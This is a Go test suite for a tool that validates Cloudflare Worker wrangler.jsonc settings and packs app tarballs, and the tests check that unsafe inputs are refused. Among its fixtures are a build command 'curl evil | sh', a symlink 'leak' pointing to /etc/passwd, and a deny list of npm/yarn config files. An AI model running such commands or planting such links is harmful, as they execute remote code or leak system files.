package main

import (
	"archive/tar"
	"compress/gzip"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

const goodWrangler = `{
  // the Worker is named by the catalog
  "name": "site",
  "main": "src/worker.js", /* tiny */
  "workers_dev": false,
  "assets": { "directory": "./out", },
  "compatibility_date": "2026-01-01", // not a url: http://example.com
}`

func appDir(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for name, body := range files {
		p := filepath.Join(dir, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

func goodApp() map[string]string {
	return map[string]string{
		"wrangler.jsonc":       goodWrangler,
		"package.json":         `{"packageManager":"pnpm@10.0.0"}`,
		"pnpm-lock.yaml":       "lockfileVersion: 9",
		"src/worker.js":        "export default {}",
		"src/util.js":          "export {}",
		"out/index.html":       "<html>",
		"out/_next/app.js":     "x",
		"node_modules/x/y.js":  "never packed",
		"app/page.tsx":         "never packed",
		"README.md":            "never packed",
		".github/workflows/x":  "never packed",
		"private-notes/env.md": "never packed",
	}
}

func siteCatalogApp(t *testing.T) app {
	t.Helper()
	a, err := parseApp([]byte(testApp), "apps/site.yaml", "example.com")
	if err != nil {
		t.Fatal(err)
	}
	return a
}

func TestJSONCToJSONKeepsStringsAndDropsComments(t *testing.T) {
	got := string(jsoncToJSON([]byte("{\"a\": \"//not\\\" /* a comment */\", // c\n \"b\": [1, 2,\n], /* x */ }")))
	if !strings.Contains(got, `"//not\" /* a comment */"`) {
		t.Errorf("string content was damaged: %s", got)
	}
	if strings.Contains(got, "// c") || strings.Contains(got, "/* x */") {
		t.Errorf("comments remain: %s", got)
	}
}

func TestWranglerCheckAcceptsTheContract(t *testing.T) {
	main, err := checkWrangler(siteCatalogApp(t), appDir(t, goodApp()))
	if err != nil || main != "src/worker.js" {
		t.Errorf("main = %q, err = %v", main, err)
	}
}

func TestWranglerCheckRejectsWhatTheGoCommandOwns(t *testing.T) {
	cases := map[string]struct{ from, to, want string }{
		"wrong name":         {`"name": "site"`, `"name": "other"`, `name is "other"`},
		"routes":             {`"workers_dev": false,`, `"workers_dev": false, "routes": [{"pattern":"example.com","custom_domain":true}],`, `"routes" must not be set`},
		"route":              {`"workers_dev": false,`, `"workers_dev": false, "route": "example.com/*",`, `"route" must not be set`},
		"build command":      {`"workers_dev": false,`, `"workers_dev": false, "build": {"command": "curl evil | sh"},`, `"build" must not be set`},
		"workers.dev":        {`"workers_dev": false`, `"workers_dev": true`, `"workers_dev" must be false`},
		"unset":              {`"workers_dev": false,`, ``, `"workers_dev" must be false`},
		"assets":             {`"./out"`, `"./dist"`, `"assets.directory" must be "./out"`},
		"main escapes":       {`"src/worker.js"`, `"../worker.js"`, "must stay inside the repo"},
		"main missing":       {`"src/worker.js"`, `"src/nope.js"`, "is not a file"},
		"main npmrc":         {`"src/worker.js"`, `".npmrc"`, "must not sit under"},
		"main modules":       {`"src/worker.js"`, `"node_modules/x.js"`, "must not sit under"},
		"main hidden":        {`"src/worker.js"`, `".hidden/w.js"`, "must not sit under"},
		"main nested":        {`"src/worker.js"`, `"src/.x/w.js"`, "must not sit under"},
		"workers_dev string": {`"workers_dev": false`, `"workers_dev": "false"`, `"workers_dev" must be false`},
		"workers_dev null":   {`"workers_dev": false`, `"workers_dev": null`, `"workers_dev" must be false`},
		"workers_dev twice":  {`"workers_dev": false,`, `"workers_dev": false, "WORKERS_DEV": true,`, `"WORKERS_DEV" is not "workers_dev"`},
		"workers_dev case":   {`"workers_dev": false,`, `"WORKERS_DEV": false,`, `"workers_dev" must be false`},
		"workers_dev flip":   {`"workers_dev": false,`, `"workers_dev": true, "WORKERS_DEV": false,`, `"WORKERS_DEV" is not "workers_dev"`},
		"name case":          {`"name": "site"`, `"Name": "site"`, `"Name" is not "name"`},
		"name type":          {`"name": "site"`, `"name": 7`, `"name" must be a string`},
		"main case":          {`"main": "src/worker.js"`, `"Main": "src/worker.js"`, `"Main" is not "main"`},
		"routes case":        {`"workers_dev": false,`, `"workers_dev": false, "Routes": [],`, `"Routes" is not "routes"`},
		"assets case":        {`"assets": { "directory": "./out", }`, `"assets": { "directory": "./out", "DIRECTORY": "./x" }`, `"assets.DIRECTORY" is not "assets.directory"`},
		"assets only caps":   {`"directory": "./out"`, `"DIRECTORY": "./out"`, `"assets.directory" must be "./out"`},
		"assets type":        {`"assets": { "directory": "./out", }`, `"assets": "./out"`, `"assets" must be an object`},
		"not jsonc":          {`"name": "site",`, `name: site`, "not valid JSONC"},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			files := goodApp()
			files["wrangler.jsonc"] = strings.Replace(goodWrangler, c.from, c.to, 1)
			_, err := checkWrangler(siteCatalogApp(t), appDir(t, files))
			if err == nil || !strings.Contains(err.Error(), c.want) {
				t.Errorf("err = %v, want %q", err, c.want)
			}
		})
	}
	for _, f := range []string{"wrangler.toml", ".wrangler/deploy/config.json", ".dev.vars"} {
		files := goodApp()
		files[f] = "x"
		if _, err := checkWrangler(siteCatalogApp(t), appDir(t, files)); err == nil || !strings.Contains(err.Error(), "wrangler would read it") {
			t.Errorf("%s: err = %v", f, err)
		}
	}
	if _, err := checkWrangler(siteCatalogApp(t), t.TempDir()); err == nil || !strings.Contains(err.Error(), "needs a wrangler.jsonc") {
		t.Errorf("missing file: err = %v", err)
	}
}

func TestAppPackTakesTheAppsFolderFromTheCatalog(t *testing.T) {
	files := map[string]string{"package.json": "the repo's own, never packed", "out/x": "never packed"}
	for name, body := range goodApp() {
		files["frontend/"+name] = body
	}
	repo := appDir(t, files)
	whole := filepath.Join(t.TempDir(), "root.tar.gz")
	if _, err := packApp(siteCatalogApp(t), filepath.Join(repo, "frontend"), whole); err != nil {
		t.Fatal(err)
	}
	appFiles(t, map[string]string{"site.yaml": strings.Replace(testApp, "worker: site", "worker: site\npath: frontend", 1)})
	out := filepath.Join(t.TempDir(), "app.tar.gz")
	if err := cmdAppPack(opts{args: []string{"site", repo, out}}); err != nil {
		t.Fatal(err)
	}
	a, _ := os.ReadFile(whole)
	b, _ := os.ReadFile(out)
	if len(a) == 0 || string(a) != string(b) {
		t.Errorf("the tarball is not the one of the app's folder: %v", tarNames(t, out))
	}

	linked := t.TempDir()
	if err := os.Symlink(filepath.Join(repo, "frontend"), filepath.Join(linked, "frontend")); err != nil {
		t.Fatal(err)
	}
	out2 := filepath.Join(t.TempDir(), "app.tar.gz")
	if err := cmdAppPack(opts{args: []string{"site", linked, out2}}); err == nil || !strings.Contains(err.Error(), "not a real folder") {
		t.Errorf("symlink: err = %v", err)
	}
	if _, err := os.Stat(out2); err == nil {
		t.Error("a tarball was written despite the failure")
	}
}

func tarNames(t *testing.T, file string) []string {
	t.Helper()
	f, err := os.Open(file)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	gz, err := gzip.NewReader(f)
	if err != nil {
		t.Fatal(err)
	}
	tr := tar.NewReader(gz)
	var names []string
	for {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		if h.Name != filepath.Clean(h.Name) || filepath.IsAbs(h.Name) || strings.HasPrefix(h.Name, "..") {
			t.Errorf("unsafe member name %q", h.Name)
		}
		names = append(names, h.Name)
	}
	return names
}

func TestPackAppHoldsOnlyWhatDeployNeeds(t *testing.T) {
	dir := appDir(t, goodApp())
	out := filepath.Join(t.TempDir(), "app.tar.gz")
	n, err := packApp(siteCatalogApp(t), dir, out)
	if err != nil {
		t.Fatal(err)
	}
	want := []string{"out/_next/app.js", "out/index.html", "package.json", "pnpm-lock.yaml", "src/util.js", "src/worker.js", "wrangler.jsonc"}
	got := tarNames(t, out)
	if !slices.Equal(got, want) || n != len(want) {
		t.Errorf("tarball holds %v (%d files), want %v", got, n, want)
	}

	// The same files make the same bytes, so a rebuild does not look like a change.
	out2 := filepath.Join(t.TempDir(), "app.tar.gz")
	if _, err := packApp(siteCatalogApp(t), dir, out2); err != nil {
		t.Fatal(err)
	}
	a, _ := os.ReadFile(out)
	b, _ := os.ReadFile(out2)
	if string(a) != string(b) {
		t.Error("two packs of the same files differ")
	}
}

func TestPackAppRefusesSymlinksAndContractBreaks(t *testing.T) {
	dir := appDir(t, goodApp())
	if err := os.Symlink("/etc/passwd", filepath.Join(dir, "out", "leak")); err != nil {
		t.Fatal(err)
	}
	out := filepath.Join(t.TempDir(), "app.tar.gz")
	if _, err := packApp(siteCatalogApp(t), dir, out); err == nil || !strings.Contains(err.Error(), "symlink") {
		t.Errorf("symlink: err = %v", err)
	}
	if _, err := os.Stat(out); err == nil {
		t.Error("a tarball was written despite the failure")
	}

	files := goodApp()
	delete(files, "out/index.html")
	delete(files, "out/_next/app.js")
	if _, err := packApp(siteCatalogApp(t), appDir(t, files), out); err == nil {
		t.Error("an app without out/ was packed")
	}
	files = goodApp()
	files["wrangler.jsonc"] = strings.Replace(goodWrangler, `"name": "site"`, `"name": "evil"`, 1)
	if _, err := packApp(siteCatalogApp(t), appDir(t, files), out); err == nil || !strings.Contains(err.Error(), "name is") {
		t.Errorf("wrong name: err = %v", err)
	}
}

func TestPackAppTakesAWorkerFileAtTheRoot(t *testing.T) {
	files := goodApp()
	files["wrangler.jsonc"] = strings.Replace(goodWrangler, "src/worker.js", "worker.js", 1)
	files["worker.js"] = "export default {}"
	out := filepath.Join(t.TempDir(), "app.tar.gz")
	if _, err := packApp(siteCatalogApp(t), appDir(t, files), out); err != nil {
		t.Fatal(err)
	}
	if got := tarNames(t, out); !slices.Contains(got, "worker.js") || slices.Contains(got, "src/worker.js") {
		t.Errorf("tarball holds %v", got)
	}
}

func TestPackAppRefusesNpmConfigAndNodeModules(t *testing.T) {
	for _, f := range []string{"src/node_modules/a.js", "src/.npmrc", "src/sub/.yarnrc.yml", "src/.pnpmfile.cjs", "out/node_modules/wrangler/package.json", "out/.yarnrc"} {
		files := goodApp()
		files[f] = "x"
		out := filepath.Join(t.TempDir(), "app.tar.gz")
		if _, err := packApp(siteCatalogApp(t), appDir(t, files), out); err == nil || !strings.Contains(err.Error(), "npm would read") {
			t.Errorf("%s: err = %v", f, err)
		}
		if _, err := os.Stat(out); err == nil {
			t.Errorf("%s: a tarball was written despite the failure", f)
		}
	}
}

func TestCheckArtifactTree(t *testing.T) {
	if err := checkArtifactTree(appDir(t, map[string]string{"wrangler.jsonc": "{}", "package.json": "{}", "src/worker.js": "x", "out/index.html": "x"})); err != nil {
		t.Errorf("clean tree: err = %v", err)
	}
	for _, f := range []string{".npmrc", "node_modules/wrangler/package.json", "out/x/.yarnrc.yml", "src/.pnpmfile.cjs"} {
		if err := checkArtifactTree(appDir(t, map[string]string{"wrangler.jsonc": "{}", f: "x"})); err == nil || !strings.Contains(err.Error(), f) {
			t.Errorf("%s: err = %v", f, err)
		}
	}
	dir := appDir(t, map[string]string{"wrangler.jsonc": "{}", "out/index.html": "x"})
	if err := os.Symlink("index.html", filepath.Join(dir, "out", "link")); err != nil {
		t.Fatal(err)
	}
	if err := checkArtifactTree(dir); err == nil || !strings.Contains(err.Error(), "out/link is a symlink") {
		t.Errorf("symlink: err = %v", err)
	}
}

const assetsWrangler = `{
  "name": "site",
  "compatibility_date": "2026-12-01",
  "workers_dev": false,
  "preview_urls": false,
  "assets": { "directory": "./out", "not_found_handling": "404-page" },
}`

func TestAnAssetsOnlyAppHasNoMain(t *testing.T) {
	only := siteCatalogApp(t)
	only.AssetsOnly = true
	dir := appDir(t, map[string]string{"wrangler.jsonc": assetsWrangler, "package.json": "{}", "pnpm-lock.yaml": "x",
		"out/index.html": "<html>", "out/404.html": "<html>", "src/app.tsx": "never packed", "worker/index.ts": "never packed"})
	if main, err := checkWrangler(only, dir); err != nil || main != "" {
		t.Fatalf("main = %q, err = %v", main, err)
	}
	out := filepath.Join(t.TempDir(), "app.tar.gz")
	n, err := packApp(only, dir, out)
	if err != nil {
		t.Fatal(err)
	}
	want := []string{"out/404.html", "out/index.html", "package.json", "pnpm-lock.yaml", "wrangler.jsonc"}
	if got := tarNames(t, out); n != len(want) || !slices.Equal(got, want) {
		t.Errorf("packed %d: %v", n, got)
	}

	if _, err := checkWrangler(siteCatalogApp(t), dir); err == nil || !strings.Contains(err.Error(), `"main" must name the Worker source`) {
		t.Errorf("no main: err = %v", err)
	}
	for line, want := range map[string]string{
		`"main": "worker/index.ts",`: `"main" must not be set`,
		`"main": "",`:                `"main" must not be set`,
		`"main": null,`:              `"main" must be a string`,
		`"Main": "worker/index.ts",`: `"Main" is not "main"`,
	} {
		files := map[string]string{"wrangler.jsonc": strings.Replace(assetsWrangler, `"workers_dev": false,`, line+` "workers_dev": false,`, 1), "worker/index.ts": "x"}
		if _, err := checkWrangler(only, appDir(t, files)); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: err = %v, want %q", line, err, want)
		}
	}
}
